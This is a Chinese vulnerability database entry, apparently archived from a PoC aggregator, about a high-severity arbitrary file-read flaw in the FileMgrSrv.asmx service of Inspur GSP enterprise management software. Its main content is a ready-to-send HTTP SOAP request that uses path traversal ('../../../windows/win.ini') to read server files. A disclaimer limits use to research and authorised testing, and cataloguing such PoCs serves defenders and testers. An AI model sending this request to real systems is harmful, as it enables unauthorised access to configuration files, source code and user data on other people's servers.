---
title: 浪潮GSP企业管理软件 FileMgrSrv.asmx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 浪潮
product: 浪潮GSP企业 管理 软件
published: '2025-07-14 11:25:30'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/44d8a66b-1403-46e6-9e96-a8450f9b1a0c
biupoc_url: https://poc.biu.life/ti/JxhLE-3XiC0IdV0RZZ_wavVxxuDocKbBx8jjKAV7MaH_SJ90E6osjtZh-L-ahvNUStSUfajixsNHVMrKcruZOSCMm0fOKX_LKpGfTepX8k48QoM5eVWQohw
references:
- https://nosec.org/m/share/5894.html
- https://cn-sec.com/archives/4294684.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B5%AA%E6%BD%AEGS%E4%BC%81%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6%E5%A4%9A%E5%A4%84%20.NET%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE%E6%BC%8F%E6%B4%9Epoc2.md
- https://blog.csdn.net/wuwenshequ/article/details/141646367
- https://cn-sec.com/archives/3011481.html
- https://blog.csdn.net/weixin_29204205/article/details/159372058
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/inspur/inspur-gs-getchildformandentitylist-deserialization.yaml
---

# 浪潮GSP企业管理软件 FileMgrSrv.asmx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JxhLE-3XiC0IdV0RZZ_wavVxxuDocKbBx8jjKAV7MaH_SJ90E6osjtZh-L-ahvNUStSUfajixsNHVMrKcruZOSCMm0fOKX_LKpGfTepX8k48QoM5eVWQohw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：浪潮GSP企业 管理 软件
- **收录日期**：2025-07-14 11:25:30
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /cwbase/service/cepp/FileMgrSrv.asmx HTTP/1.1
Host: 
SOAPAction: "http://tempuri.org/GetFileContent"
Content-Type: text/xml; charset=utf-8

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetFileContent xmlns="http://tempuri.org/">
      <storePath>../../../windows/win.ini</storePath>
      <offSet>1</offSet>
    </GetFileContent>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_浪潮gsp企业管理软件-filemgrsrv-asmx-文件读取漏洞.http`](../../pocs/2025/2025_浪潮gsp企业管理软件-filemgrsrv-asmx-文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/44d8a66b-1403-46e6-9e96-a8450f9b1a0c
- https://nosec.org/m/share/5894.html
- https://cn-sec.com/archives/4294684.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B5%AA%E6%BD%AEGS%E4%BC%81%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6%E5%A4%9A%E5%A4%84%20.NET%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE%E6%BC%8F%E6%B4%9Epoc2.md
- https://blog.csdn.net/wuwenshequ/article/details/141646367
- https://cn-sec.com/archives/3011481.html
- https://blog.csdn.net/weixin_29204205/article/details/159372058
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/inspur/inspur-gs-getchildformandentitylist-deserialization.yaml
